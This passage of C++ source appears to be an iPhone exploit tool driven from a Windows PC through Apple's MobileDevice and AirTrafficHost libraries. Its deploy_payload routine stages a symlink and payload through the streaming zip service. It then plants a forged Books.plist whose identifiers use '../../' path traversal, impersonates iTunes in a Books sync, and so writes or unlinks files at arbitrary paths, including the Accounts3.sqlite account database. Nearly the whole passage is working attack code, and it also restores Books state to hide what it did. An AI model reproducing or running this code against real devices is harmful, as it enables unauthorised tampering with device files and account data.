    CFStringRef kBooks = pfn_CFStringCreateWithCString(nullptr, "Books", 0x08000100);
    CFStringRef kPID = pfn_CFStringCreateWithCString(nullptr, "Persistent ID", 0x08000100);
    CFStringRef kItemID = pfn_CFStringCreateWithCString(nullptr, "Item ID", 0x08000100);
    CFStringRef kDSID = pfn_CFStringCreateWithCString(nullptr, "DSID", 0x08000100);
    CFStringRef vDSID = pfn_CFStringCreateWithCString(nullptr, "1", 0x08000100);

    std::vector<CFDictionaryRef> rows;
    for (size_t i = 0; i < identifiers.size(); i++) {
        std::string itemIdStr = std::to_string(i + 1);
        CFStringRef vPID = pfn_CFStringCreateWithCString(nullptr, identifiers[i].c_str(), 0x08000100);
        CFStringRef vItemID = pfn_CFStringCreateWithCString(nullptr, itemIdStr.c_str(), 0x08000100);
        const void* rowKeys[] = {kDSID, kItemID, kPID};
        const void* rowVals[] = {vDSID, vItemID, vPID};
        CFDictionaryRef row = pfn_CFDictionaryCreate(nullptr, rowKeys, rowVals, 3,
            pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);
        rows.push_back(row);
        pfn_CFRelease(vPID);
        pfn_CFRelease(vItemID);
    }

    CFArrayRef booksArray = pfn_CFArrayCreate(nullptr, (const void**)rows.data(), (long)rows.size(), pfn_kCFTypeArrayCallBacks);
    const void* rootKeys[] = {kBooks};
    const void* rootVals[] = {booksArray};
    CFDictionaryRef rootDict = pfn_CFDictionaryCreate(nullptr, rootKeys, rootVals, 1,
        pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);

    CFDataRef data = pfn_CFPropertyListCreateData(nullptr, rootDict, 100, 0, nullptr);
    if (data) {
        const uint8_t* ptr = pfn_CFDataGetBytePtr(data);
        long len = pfn_CFDataGetLength(data);
        if (ptr && len > 0) result.assign(ptr, ptr + len);
        pfn_CFRelease(data);
    }

    pfn_CFRelease(rootDict);
    pfn_CFRelease(booksArray);
    for (auto r : rows) pfn_CFRelease(r);
    pfn_CFRelease(kBooks);
    pfn_CFRelease(kPID);
    pfn_CFRelease(kItemID);
    pfn_CFRelease(kDSID);
    pfn_CFRelease(vDSID);
    return result;
}

static void device_notification_cb(AMDeviceNotificationCallbackInfo* info, void* context) {
    (void)context;
    if (!info || !info->device || info->message != 1 || g_TargetDevice) return;
    if (pfn_AMDeviceGetInterfaceType && pfn_AMDeviceGetInterfaceType(info->device) != 1) return;
    CFStringRef identifier = pfn_AMDeviceCopyDeviceIdentifier(info->device);
    if (!identifier) return;
    if (pfn_CFEqual(identifier, g_TargetIdentifier)) {
        g_TargetDevice = (AMDeviceRef)pfn_CFRetain(info->device);
        if (pfn_CFRunLoopGetMain && pfn_CFRunLoopStop) {
            pfn_CFRunLoopStop(pfn_CFRunLoopGetMain());
        }
    }
    pfn_CFRelease(identifier);
}

static void try_pair_device(AMDeviceRef device) {
    if (pfn_AMDeviceIsPaired && !pfn_AMDeviceIsPaired(device) && pfn_AMDevicePair) {
        pfn_AMDevicePair(device);
    }
    if (pfn_AMDeviceValidatePairing) {
        int valSt = pfn_AMDeviceValidatePairing(device);
        if (valSt != 0 && pfn_AMDevicePair) {
            pfn_AMDevicePair(device);
            pfn_AMDeviceValidatePairing(device);
        }
    }
}

static int start_device_session(AMDeviceRef device) {
    if (!device || !pfn_AMDeviceStartSession) return -1;

    auto attempt = [&]() -> int {
        try_pair_device(device);
        if (pfn_AMDeviceStopSession) pfn_AMDeviceStopSession(device);
        int st = pfn_AMDeviceStartSession(device);
        // Another in-process session already exists — treat as ready.
        if (st == kAMDSessionActiveError) return 0;
        return st;
    };

    int st = attempt();
    if (st == 0) return 0;
    if (st == kAMDPasswordProtectedError) return st;

    for (int i = 0; i < 3; ++i) {
        Sleep(350 * (i + 1));
        if (pfn_AMDeviceDisconnect) pfn_AMDeviceDisconnect(device);
        Sleep(200);
        if (pfn_AMDeviceConnect && pfn_AMDeviceConnect(device) != 0) continue;
        st = attempt();
        if (st == 0) return 0;
        if (st == kAMDPasswordProtectedError) return st;
    }
    return st;
}

static bool wait_for_target_device(double seconds) {
    if (!g_TargetIdentifier) return false;
    AMDeviceNotificationRef sub = nullptr;
    CFDictionaryRef options = nullptr;
    CFStringRef kOpt1 = nullptr;
    CFStringRef kOpt2 = nullptr;
    CFStringRef kOpt3 = nullptr;
    CFStringRef kOpt4 = nullptr;
    CFStringRef kOpt5 = nullptr;

    if (pfn_AMDeviceNotificationSubscribeWithOptions && pfn_CFDictionaryCreate && pfn_kCFBooleanTrue) {
        kOpt1 = pfn_CFStringCreateWithCString(nullptr, "NotificationOptionSearchForPairedDevices", 0x08000100);
        kOpt2 = pfn_CFStringCreateWithCString(nullptr, "NotificationOptionSearchForPairedDevicesViaDirectConnectionsOnly", 0x08000100);
        kOpt3 = pfn_CFStringCreateWithCString(nullptr, "NotificationOptionSearchForWiFiPairableDevices", 0x08000100);
        kOpt4 = pfn_CFStringCreateWithCString(nullptr, "NotificationOptionEnableRemoteXPC", 0x08000100);
        kOpt5 = pfn_CFStringCreateWithCString(nullptr, "NotificationOptionEnableUSBMux", 0x08000100);
        const void* optKeys[] = {kOpt1, kOpt2, kOpt3, kOpt4, kOpt5};
        const void* optVals[] = {pfn_kCFBooleanTrue, pfn_kCFBooleanFalse, pfn_kCFBooleanFalse, pfn_kCFBooleanTrue, pfn_kCFBooleanTrue};
        options = pfn_CFDictionaryCreate(nullptr, optKeys, optVals, 5,
            pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);
        pfn_AMDeviceNotificationSubscribeWithOptions(device_notification_cb, 0, 0, nullptr, &sub, options);
    }
    if (!sub && pfn_AMDeviceNotificationSubscribe) {
        pfn_AMDeviceNotificationSubscribe(device_notification_cb, 0, 0, nullptr, &sub);
    }
    if (sub && pfn_CFRunLoopRunInMode && pfn_kCFRunLoopDefaultMode) {
        pfn_CFRunLoopRunInMode(pfn_kCFRunLoopDefaultMode, seconds, 0);
    }
    if (sub && pfn_AMDeviceNotificationUnsubscribe) pfn_AMDeviceNotificationUnsubscribe(sub);
    if (options) pfn_CFRelease(options);
    if (kOpt1) pfn_CFRelease(kOpt1);
    if (kOpt2) pfn_CFRelease(kOpt2);
    if (kOpt3) pfn_CFRelease(kOpt3);
    if (kOpt4) pfn_CFRelease(kOpt4);
    if (kOpt5) pfn_CFRelease(kOpt5);
    return g_TargetDevice != nullptr;
}

static uint64_t afc_file_size(AFCConnectionRef afc, const std::string& path) {
    if (!afc || !pfn_AFCFileInfoOpen || !pfn_AFCKeyValueRead) return 0;
    AFCKeyValueRef info = nullptr;
    if (pfn_AFCFileInfoOpen(afc, path.c_str(), &info) != 0 || !info) return 0;
    uint64_t size = 0;
    char* key = nullptr;
    char* value = nullptr;
    while (pfn_AFCKeyValueRead(info, &key, &value) == 0 && key && value) {
        if (std::strcmp(key, "st_size") == 0) {
            size = std::strtoull(value, nullptr, 10);
            break;
        }
        key = nullptr; value = nullptr;
    }
    if (pfn_AFCKeyValueClose) pfn_AFCKeyValueClose(info);
    return size;
}

static bool afc_path_exists(AFCConnectionRef afc, const std::string& path) {
    if (!afc || !pfn_AFCFileInfoOpen) return false;
    AFCKeyValueRef info = nullptr;
    int st = pfn_AFCFileInfoOpen(afc, path.c_str(), &info);
    if (info && pfn_AFCKeyValueClose) pfn_AFCKeyValueClose(info);
    return st == 0;
}

static std::string afc_file_kind(AFCConnectionRef afc, const std::string& path) {
    if (!afc || !pfn_AFCFileInfoOpen || !pfn_AFCKeyValueRead) return {};
    AFCKeyValueRef info = nullptr;
    if (pfn_AFCFileInfoOpen(afc, path.c_str(), &info) != 0 || !info) return {};
    std::string kind;
    char* key = nullptr;
    char* value = nullptr;
    while (pfn_AFCKeyValueRead(info, &key, &value) == 0 && key && value) {
        if (std::strcmp(key, "st_ifmt") == 0) {
            kind = value;
            break;
        }
        key = nullptr; value = nullptr;
    }
    if (pfn_AFCKeyValueClose) pfn_AFCKeyValueClose(info);
    return kind;
}

struct AfcReadOut {
    bool ok = false;
    std::vector<uint8_t> data;
};

static AfcReadOut afc_read_limit(AFCConnectionRef afc, const std::string& path, uint64_t limit) {
    AfcReadOut out;
    if (!afc || !pfn_AFCFileRefOpen || !pfn_AFCFileRefRead) return out;
    const uint64_t size = afc_file_size(afc, path);
    if (size > limit) return out;
    if (size == 0) {
        out.ok = afc_path_exists(afc, path);
        return out;
    }
    AFCFileRef f = nullptr;
    if (pfn_AFCFileRefOpen(afc, path.c_str(), 1, &f) != 0 || !f) return out;
    out.data.resize(static_cast<size_t>(size));
    size_t offset = 0;
    int st = 0;
    while (offset < out.data.size()) {
        unsigned long long length = static_cast<unsigned long long>(out.data.size() - offset);
        st = pfn_AFCFileRefRead(afc, f, out.data.data() + offset, &length);
        if (st != 0 || length == 0 || length > out.data.size() - offset) break;
        offset += static_cast<size_t>(length);
    }
    const int cl = pfn_AFCFileRefClose(afc, f);
    if (st != 0 || cl != 0 || offset != out.data.size()) {
        out.data.clear();
        return out;
    }
    out.ok = true;
    return out;
}

static std::vector<uint8_t> afc_read_exact(AFCConnectionRef afc, const std::string& path) {
    auto r = afc_read_limit(afc, path, 16ull * 1024 * 1024);
    if (!r.ok) r.data.clear();
    return r.data;
}

static bool afc_write_data(AFCConnectionRef afc, const std::string& path, const uint8_t* data, size_t len) {
    if (!afc || !pfn_AFCFileRefOpen || (len > 0 && !data)) return false;
    const unsigned long long modes[] = {3, 2, 4};
    for (unsigned long long mode : modes) {
        AFCFileRef f = nullptr;
        if (pfn_AFCFileRefOpen(afc, path.c_str(), mode, &f) != 0 || !f) continue;
        bool wok = true;
        size_t off = 0;
        while (off < len) {
            const size_t remain = len - off;
            const unsigned long long chunk = remain > 65536 ? 65536ull : static_cast<unsigned long long>(remain);
            if (pfn_AFCFileRefWrite(afc, f, data + off, chunk) != 0) {
                wok = false;
                break;
            }
            off += static_cast<size_t>(chunk);
        }
        int cl = pfn_AFCFileRefClose(afc, f);
        if (wok && cl == 0) return true;
    }
    return false;
}

static std::vector<std::string> afc_list_names(AFCConnectionRef afc, const std::string& path) {
    std::vector<std::string> names;
    if (!pfn_AFCDirectoryOpen) return names;
    AFCDirectoryRef dir = nullptr;
    if (pfn_AFCDirectoryOpen(afc, path.c_str(), &dir) != 0 || !dir) return names;
    char* raw = nullptr;
    while (pfn_AFCDirectoryRead(afc, dir, &raw) == 0) {
        if (!raw) break;
        std::string name(raw);
        if (name != "." && name != "..") names.push_back(name);
        raw = nullptr;
    }
    pfn_AFCDirectoryClose(afc, dir);
    return names;
}

static bool remove_if_present(AFCConnectionRef afc, const std::string& path) {
    if (!pfn_AFCRemovePath) return false;
    if (afc_file_kind(afc, path) == "S_IFDIR") return false;
    if (!afc_path_exists(afc, path)) return true;
    int st = pfn_AFCRemovePath(afc, path.c_str());
    return st == 0 && !afc_path_exists(afc, path);
}

static void afc_remove_tree(AFCConnectionRef afc, const std::string& path, int depth = 0) {
    if (depth > 32 || !afc_path_exists(afc, path)) return;
    AFCDirectoryRef dir = nullptr;
    if (pfn_AFCDirectoryOpen(afc, path.c_str(), &dir) == 0 && dir) {
        char* raw = nullptr;
        std::vector<std::string> children;
        while (pfn_AFCDirectoryRead(afc, dir, &raw) == 0) {
            if (!raw) break;
            std::string name(raw);
            if (name != "." && name != "..") children.push_back(name);
            raw = nullptr;
        }
        pfn_AFCDirectoryClose(afc, dir);
        for (const auto& child : children) {
            afc_remove_tree(afc, path + "/" + child, depth + 1);
        }
    }
    pfn_AFCRemovePath(afc, path.c_str());
}

static void clean_preflight(AFCConnectionRef afc) {
    const char* roots[] = {".", "", "Airlock", "Books/Sync"};
    for (const char* root : roots) {
        for (const auto& name : afc_list_names(afc, root)) {
            if (name.rfind("airlift-", 0) != 0) continue;
            std::string p = (root[0] == '\0' || std::strcmp(root, ".") == 0)
                ? name : (std::string(root) + "/" + name);
            if (afc_file_kind(afc, p) == "S_IFDIR") afc_remove_tree(afc, p);
            else remove_if_present(afc, p);
        }
    }
}

static bool has_airlift_leftovers(AFCConnectionRef afc) {
    const char* roots[] = {".", "", "Airlock", "Books/Sync"};
    for (const char* root : roots) {
        for (const auto& name : afc_list_names(afc, root)) {
            if (name.rfind("airlift-", 0) == 0) return true;
        }
    }
    return false;
}

static bool wait_books_clear(AFCConnectionRef afc) {
    for (int i = 0; i < 20; i++) {
        if (!has_airlift_leftovers(afc)) return true;
        clean_preflight(afc);
        std::this_thread::sleep_for(std::chrono::milliseconds(250));
    }
    return !has_airlift_leftovers(afc);
}

static bool wait_for_path_state(AFCConnectionRef afc, const std::string& path, bool shouldExist) {
    for (int i = 0; i < 40; i++) {
        if (afc_path_exists(afc, path) == shouldExist) return true;
        std::this_thread::sleep_for(std::chrono::milliseconds(250));
    }
    return afc_path_exists(afc, path) == shouldExist;
}

static bool wait_for_relocated_symlink(AFCConnectionRef afc, const std::string& linkDestination) {
    for (int i = 0; i < 40; i++) {
        for (const std::string& path : {std::string("Books/Sync/") + linkDestination, linkDestination}) {
            if (afc_path_exists(afc, path)) {
                std::string kind = afc_file_kind(afc, path);
                if (kind == "S_IFLNK" || kind == "S_IFDIR") return true;
            }
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(250));
    }
    return false;
}

static void unlink_leaf_through_link(AFCConnectionRef afc, const std::string& parent, const std::string& leaf) {
    if (!pfn_AFCRemovePath || parent.empty() || leaf.empty()) return;
    if (!afc_path_exists(afc, parent)) return;
    std::string pk = afc_file_kind(afc, parent);
    if (pk != "S_IFLNK" && pk != "S_IFDIR") return;
    std::string path = parent + "/" + leaf;
    if (afc_file_kind(afc, path) == "S_IFDIR") return;
    int st = pfn_AFCRemovePath(afc, path.c_str());
    logf("[atc] unlink %s st=%d exists=%d", path.c_str(), st, afc_path_exists(afc, path) ? 1 : 0);
    if (st == 0 && !afc_path_exists(afc, path)) return;
    if (pfn_AFCFileRefOpen) {
        AFCFileRef f = nullptr;
        if (pfn_AFCFileRefOpen(afc, path.c_str(), 3, &f) == 0 && f) {
            pfn_AFCFileRefClose(afc, f);
        }
        int st2 = pfn_AFCRemovePath(afc, path.c_str());
        logf("[atc] unlink-after-open %s st=%d exists=%d", path.c_str(), st2, afc_path_exists(afc, path) ? 1 : 0);
    }
}

static void unlink_account_db_through_link(AFCConnectionRef afc, const std::string& linkDest, const std::string& leafName) {
    if (!wait_for_relocated_symlink(afc, linkDest)) return;
    const std::string suffixes[] = {"", "-wal", "-shm", "-journal", ".lock"};
    for (const auto& suf : suffixes) {
        unlink_leaf_through_link(afc, linkDest, leafName + suf);
        unlink_leaf_through_link(afc, std::string("Books/Sync/") + linkDest, leafName + suf);
    }
}

static const char* kTrackedBooksFiles[] = {
    "Books/Books.plist",
    "Books/Sync/Books.plist",
    "Books/Sync/Upload.plist",
    "Books/Sync/Database/OutstandingAssets_4.sqlite",
    "Books/Sync/Database/OutstandingAssets_4.sqlite-shm",
    "Books/Sync/Database/OutstandingAssets_4.sqlite-wal"
};
static const char* kTrackedBooksDirs[] = {"Books", "Books/Sync", "Books/Sync/Database"};

struct BooksSnapshot {
    bool ok = false;
    struct FileSnap { std::string path; bool exists = false; std::vector<uint8_t> data; };
    struct DirSnap { std::string path; bool exists = false; };
    std::vector<FileSnap> files;
    std::vector<DirSnap> dirs;
};

static bool afc_ensure_dir(AFCConnectionRef afc, const std::string& path) {
    if (afc_path_exists(afc, path)) return afc_file_kind(afc, path) == "S_IFDIR";
    return pfn_AFCDirectoryCreate && pfn_AFCDirectoryCreate(afc, path.c_str()) == 0;
}

static BooksSnapshot snapshot_books_state(AFCConnectionRef afc) {
    BooksSnapshot snap;
    for (const char* raw : kTrackedBooksFiles) {
        BooksSnapshot::FileSnap f;
        f.path = raw;
        f.exists = afc_path_exists(afc, f.path);
        if (f.exists) {
            if (afc_file_kind(afc, f.path) != "S_IFREG") return snap;
            auto r = afc_read_limit(afc, f.path, 128ull * 1024 * 1024);
            if (!r.ok) return snap;
            f.data = std::move(r.data);
        }
        snap.files.push_back(std::move(f));
    }
    for (const char* raw : kTrackedBooksDirs) {
        BooksSnapshot::DirSnap d;
        d.path = raw;
        d.exists = afc_path_exists(afc, d.path);
        if (d.exists && afc_file_kind(afc, d.path) != "S_IFDIR") return snap;
        snap.dirs.push_back(std::move(d));
    }
    snap.ok = true;
    return snap;
}

static bool restore_books_state(AFCConnectionRef afc, const BooksSnapshot& snap) {
    if (!snap.ok) return false;
    for (const auto& d : snap.dirs) {
        if (d.exists && !afc_ensure_dir(afc, d.path)) return false;
    }
    for (const auto& f : snap.files) {
        if (f.exists) {
            auto slash = f.path.find_last_of('/');
            if (slash != std::string::npos && slash > 0) {
                if (!afc_ensure_dir(afc, f.path.substr(0, slash))) return false;
            }
            if (!afc_write_data(afc, f.path, f.data.data(), f.data.size())) return false;
        } else {
            if (afc_file_kind(afc, f.path) == "S_IFDIR") continue;
            if (!remove_if_present(afc, f.path)) return false;
        }
    }
    return true;
}

static bool wait_recovered_bytes_match(
    AFCConnectionRef afc,
    const std::string& recovered,
    const std::string& liveThroughLink,
    const std::vector<uint8_t>& expected,
    int maxAttempts
) {
    if (expected.empty() || expected.size() > 16 * 1024 * 1024) return false;
    for (int i = 0; i < std::max(1, maxAttempts); i++) {
        if (!liveThroughLink.empty() && afc_file_kind(afc, liveThroughLink) == "S_IFREG") {
            auto obs = afc_read_limit(afc, liveThroughLink, 16ull * 1024 * 1024);
            if (obs.ok && obs.data == expected) return true;
        }
        for (const std::string& p : {recovered, std::string("Books/Sync/") + recovered}) {
            auto obs = afc_read_exact(afc, p);
            if (!obs.empty() && obs == expected) return true;
        }
        if (i + 1 < maxAttempts) std::this_thread::sleep_for(std::chrono::milliseconds(250));
    }
    return false;
}

} // namespace

bool is_available() {
    return init_dlls();
}

DeployResult deploy_payload(
    const std::string& udid,
    const std::string& target_dir,
    const std::string& leaf_name,
    const std::vector<uint8_t>& payload,
    bool strict_account_finish,
    bool unlink_existing_only
) {
    DeployResult res;
    if (!init_dlls()) {
        res.error_message = "Apple MobileDevice/AirTrafficHost DLLs unavailable";
        return res;
    }

    std::lock_guard<std::mutex> mdLock(g_mdMtx);
    g_TargetDevice = nullptr;
    g_TargetIdentifier = pfn_CFStringCreateWithCString(nullptr, udid.c_str(), 0x08000100);
    if (!wait_for_target_device(3.0) && !wait_for_target_device(2.0)) {
        pfn_CFRelease(g_TargetIdentifier);
        res.error_message = "Device not found by MobileDevice (unlock iPhone and tap Trust)";
        return res;
    }

    AMDeviceRef device = g_TargetDevice;
    if (pfn_AMDeviceConnect(device) != 0) {
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        res.error_message = "USB connect failed (replug cable and tap Trust)";
        return res;
    }

    int sessSt = start_device_session(device);
    if (sessSt != 0) {
        pfn_AMDeviceDisconnect(device);
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        res.error_message = session_error_text(sessSt);
        return res;
    }

    AMDServiceConnectionRef afcService = nullptr;
    CFStringRef afcName = pfn_CFStringCreateWithCString(nullptr, "com.apple.afc", 0x08000100);
    int afcSvcSt = pfn_AMDeviceSecureStartService(device, afcName, nullptr, &afcService);
    pfn_CFRelease(afcName);

    AFCConnectionRef afc = nullptr;
    if (afcSvcSt == 0 && afcService) {
        int sock = pfn_AMDServiceConnectionGetSocket(afcService);
        pfn_AFCConnectionOpen(sock, 0, &afc);
        void* sec = pfn_AMDServiceConnectionGetSecureIOContext(afcService);
        if (afc && sec) {
            pfn_AFCConnectionSetSecureContext(afc, sec);
            pfn_AFCConnectionSetDisposeSecureContextOnInvalidate(afc, 0);
            pfn_AFCConnectionSetIOTimeout(afc, 30);
        }
    }

    if (!afc) {
        pfn_AMDeviceStopSession(device);
        pfn_AMDeviceDisconnect(device);
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        res.error_message = "Failed to open AFC connection";
        return res;
    }

    clean_preflight(afc);
    if (!wait_books_clear(afc)) {
        pfn_AFCConnectionClose(afc);
        pfn_AMDeviceStopSession(device);
        pfn_AMDeviceDisconnect(device);
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        res.error_message = "Device Books staging busy";
        return res;
    }

    BooksSnapshot booksSnap = snapshot_books_state(afc);
    if (!booksSnap.ok) {
        pfn_AFCConnectionClose(afc);
        pfn_AMDeviceStopSession(device);
        pfn_AMDeviceDisconnect(device);
        pfn_CFRelease(device);
        pfn_CFRelease(g_TargetIdentifier);
        res.error_message = "Failed to snapshot Books state";
        return res;
    }

    std::string token = random_hex_token(10);
    std::string source = "airlift-src-" + token;
    std::string linkDestination = "airlift-link-" + token;
    std::string recovered = "airlift-recovered-" + token;

    std::string linkIdentifier = "../../" + source + "/p0/p1/p2/link";
    std::string payloadIdentifier = "../../" + source + "/payload";
    std::string absTarget = target_dir;
    if (!absTarget.empty() && absTarget.back() != '/') absTarget += '/';
    absTarget += leaf_name;
    std::string targetIdentifier = absTarget;
    const char* mobilePrefix = "/var/mobile/";
    if (absTarget.rfind(mobilePrefix, 0) == 0) {
        targetIdentifier = std::string("../../../") + absTarget.substr(std::strlen(mobilePrefix));
    }

    const bool atcEmptyPlist = unlink_existing_only && leaf_name != "Accounts3.sqlite";
    std::vector<uint8_t> body = payload;
    if (atcEmptyPlist) body.assign(16, 0);

    std::vector<std::string> identifiers = {linkIdentifier};
    std::vector<std::string> destinations = {linkDestination};
    if (unlink_existing_only && !atcEmptyPlist) {
        identifiers.push_back(targetIdentifier);
        destinations.push_back(recovered);
    } else {
        identifiers.push_back(payloadIdentifier);
        identifiers.push_back(targetIdentifier);
        destinations.push_back(linkDestination + "/" + leaf_name);
        destinations.push_back(recovered);
    }

    auto archiveBytes = build_streaming_zip(target_dir, body);
    auto booksPlist = build_books_binary_plist(identifiers);

    AMDServiceConnectionRef zipService = nullptr;
    CFStringRef zipName = pfn_CFStringCreateWithCString(nullptr, "com.apple.streaming_zip_conduit", 0x08000100);
    int zipServiceSt = pfn_AMDeviceSecureStartService(device, zipName, nullptr, &zipService);
    pfn_CFRelease(zipName);

    bool archiveSent = false;
    if (zipServiceSt == 0 && zipService) {
        CFStringRef kMediaSubdir = pfn_CFStringCreateWithCString(nullptr, "MediaSubdir", 0x08000100);
        CFStringRef vSource = pfn_CFStringCreateWithCString(nullptr, source.c_str(), 0x08000100);
        const void* keys[] = {kMediaSubdir};
        const void* values[] = {vSource};
        CFDictionaryRef msg = pfn_CFDictionaryCreate(nullptr, keys, values, 1,
            pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);
        int msgSt = pfn_AMDServiceConnectionSendMessage(zipService, msg, 200);
        pfn_CFRelease(msg);
        pfn_CFRelease(kMediaSubdir);
        pfn_CFRelease(vSource);

        if (msgSt == 0) {
            const uint8_t* cursor = archiveBytes.data();
            size_t remaining = archiveBytes.size();
            archiveSent = true;
            while (remaining > 0) {
                int sent = pfn_AMDServiceConnectionSend(zipService, cursor, remaining);
                if (sent <= 0) {
                    archiveSent = false;
                    break;
                }
                cursor += sent;
                remaining -= sent;
            }
        }
        CFTypeRef zipResp = nullptr;
        long long zipFmt = 200;
        pfn_AMDServiceConnectionReceiveMessage(zipService, &zipResp, &zipFmt);
        if (zipResp) pfn_CFRelease(zipResp);
        pfn_AMDServiceConnectionInvalidate(zipService);
    }

    bool sourceReady = archiveSent
        && wait_for_path_state(afc, source, true)
        && wait_for_path_state(afc, source + "/p0/p1/p2/link", true)
        && wait_for_path_state(afc, source + "/payload", true);

    pfn_AFCDirectoryCreate(afc, "Books");
    pfn_AFCDirectoryCreate(afc, "Books/Sync");
    bool booksWritten = sourceReady && afc_write_data(afc, "Books/Sync/Books.plist", booksPlist.data(), booksPlist.size());
    if (booksWritten) {
        afc_write_data(afc, "Books/Books.plist", booksPlist.data(), booksPlist.size());
    }

    res.stage_succeeded = (archiveSent && booksWritten);
    bool airTrafficAttempted = res.stage_succeeded;
    if (!res.stage_succeeded) {
        res.error_message = !archiveSent ? "AFC zip archive staging failed" :
                            (!sourceReady ? "Staged symlink/payload not visible in AFC" : "Failed to write Books/Sync/Books.plist");
    }

    if (res.stage_succeeded) {
        logf("[atc] syncing %s/%s...", target_dir.c_str(), leaf_name.c_str());
        ATHostConnectionRef atc = pfn_ATHostConnectionCreate(g_TargetIdentifier);
        if (!atc) {
            res.error_message = "ATHostConnectionCreate returned null";
        } else {
            bool syncAllowed = false;
            for (int i = 0; i < 40 && !syncAllowed; i++) {
                CFDictionaryRef msg = pfn_ATHostConnectionReadMessage(atc);
                if (!msg) {
                    std::this_thread::sleep_for(std::chrono::milliseconds(200));
                    continue;
                }
                CFStringRef name = (CFStringRef)pfn_ATCFMessageGetName(msg);
                std::string nameStr = name ? cf_to_std(name) : "";
                if (nameStr == "SyncAllowed") syncAllowed = true;
                else if (nameStr == "SyncFailed") {
                    pfn_CFRelease(msg);
                    break;
                }
                pfn_CFRelease(msg);
            }
            if (!syncAllowed) {
                res.error_message = "Timeout waiting for SyncAllowed from device";
            }

            if (syncAllowed) {
                CFStringRef kType = pfn_CFStringCreateWithCString(nullptr, "Type", 0x08000100);
                CFStringRef vType = pfn_CFStringCreateWithCString(nullptr, "iTunes", 0x08000100);
                CFStringRef kVersion = pfn_CFStringCreateWithCString(nullptr, "Version", 0x08000100);
                CFStringRef vVersion = pfn_CFStringCreateWithCString(nullptr, "13.7.0.161", 0x08000100);
                CFStringRef kMacOS = pfn_CFStringCreateWithCString(nullptr, "MacOSVersion", 0x08000100);
                CFStringRef vMacOS = pfn_CFStringCreateWithCString(nullptr, "Version 14.7.1 (Build 23H222)", 0x08000100);
                CFStringRef kHostName = pfn_CFStringCreateWithCString(nullptr, "SyncHostName", 0x08000100);
                CFStringRef vHostName = pfn_CFStringCreateWithCString(nullptr, "airlift", 0x08000100);
                CFStringRef kLibID = pfn_CFStringCreateWithCString(nullptr, "LibraryID", 0x08000100);
                CFUUIDRef uuid = pfn_CFUUIDCreate(nullptr);
                CFStringRef vLibID = pfn_CFUUIDCreateString(nullptr, uuid);
                pfn_CFRelease(uuid);

                CFStringRef kBook = pfn_CFStringCreateWithCString(nullptr, "Book", 0x08000100);
                const void* bookArr[] = {kBook};
                CFArrayRef syncArray = pfn_CFArrayCreate(nullptr, bookArr, 1, pfn_kCFTypeArrayCallBacks);
                CFStringRef kClasses = pfn_CFStringCreateWithCString(nullptr, "SyncedDataclasses", 0x08000100);
                CFStringRef kTypes = pfn_CFStringCreateWithCString(nullptr, "SyncedAssetTypes", 0x08000100);
                CFStringRef kWake = pfn_CFStringCreateWithCString(nullptr, "Wakeable", 0x08000100);
                const void* hKeys[] = {kType, kVersion, kMacOS, kHostName, kLibID, kClasses, kTypes, kWake};
                const void* hVals[] = {vType, vVersion, vMacOS, vHostName, vLibID, syncArray, syncArray, pfn_kCFBooleanFalse};
                CFDictionaryRef hostInfo = pfn_CFDictionaryCreate(nullptr, hKeys, hVals, 8,
                    pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);

                pfn_ATHostConnectionSendHostInfo(atc, hostInfo);
                std::this_thread::sleep_for(std::chrono::milliseconds(200));

                const void* dcArr[] = {kBook};
                CFArrayRef dataclasses = pfn_CFArrayCreate(nullptr, dcArr, 1, pfn_kCFTypeArrayCallBacks);
                CFDictionaryRef emptyDict = pfn_CFDictionaryCreate(nullptr, nullptr, nullptr, 0,
                    pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);
                pfn_ATHostConnectionSendSyncRequest(atc, dataclasses, emptyDict, hostInfo);

                bool ready = false;
                for (int i = 0; i < 50 && !ready; i++) {
                    CFDictionaryRef msg = pfn_ATHostConnectionReadMessage(atc);
                    if (!msg) {
                        std::this_thread::sleep_for(std::chrono::milliseconds(200));
                        continue;
                    }
                    CFStringRef name = (CFStringRef)pfn_ATCFMessageGetName(msg);
                    std::string nameStr = name ? cf_to_std(name) : "";
                    if (nameStr == "ReadyForSync") ready = true;
                    else if (nameStr == "SyncFailed") {
                        pfn_CFRelease(msg);
                        break;
                    }
                    pfn_CFRelease(msg);
                }
                if (!ready) {
                    res.error_message = "Timeout waiting for ReadyForSync from device";
                }

                if (ready) {
                    int intOne = 1;
                    CFNumberRef numOne = pfn_CFNumberCreate(nullptr, 9, &intOne);
                    const void* stKeys[] = {kBook};
                    const void* stVals[] = {numOne};
                    CFDictionaryRef syncTypes = pfn_CFDictionaryCreate(nullptr, stKeys, stVals, 1,
                        pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);
                    CFDictionaryRef anchors = pfn_CFDictionaryCreate(nullptr, nullptr, nullptr, 0,
                        pfn_kCFTypeDictionaryKeyCallBacks, pfn_kCFTypeDictionaryValueCallBacks);
                    pfn_ATHostConnectionSendMetadataSyncFinished(atc, syncTypes, anchors);
                    pfn_CFRelease(numOne);
                    pfn_CFRelease(syncTypes);
                    pfn_CFRelease(anchors);

                    CFDictionaryRef assetManifest = nullptr;
                    CFStringRef kManifest = pfn_CFStringCreateWithCString(nullptr, "AssetManifest", 0x08000100);
                    auto deadline = std::chrono::steady_clock::now() + std::chrono::seconds(25);
                    int pingCount = 0;
                    for (int i = 0; i < 40 && !assetManifest; i++) {
                        if (std::chrono::steady_clock::now() >= deadline) break;
                        CFDictionaryRef msg = pfn_ATHostConnectionReadMessage(atc);
                        if (!msg) {
                            std::this_thread::sleep_for(std::chrono::milliseconds(100));
                            continue;
                        }
                        CFStringRef name = (CFStringRef)pfn_ATCFMessageGetName(msg);
                        std::string nameStr = name ? cf_to_std(name) : "";
                        if (nameStr == "Ping") {
                            pingCount++;
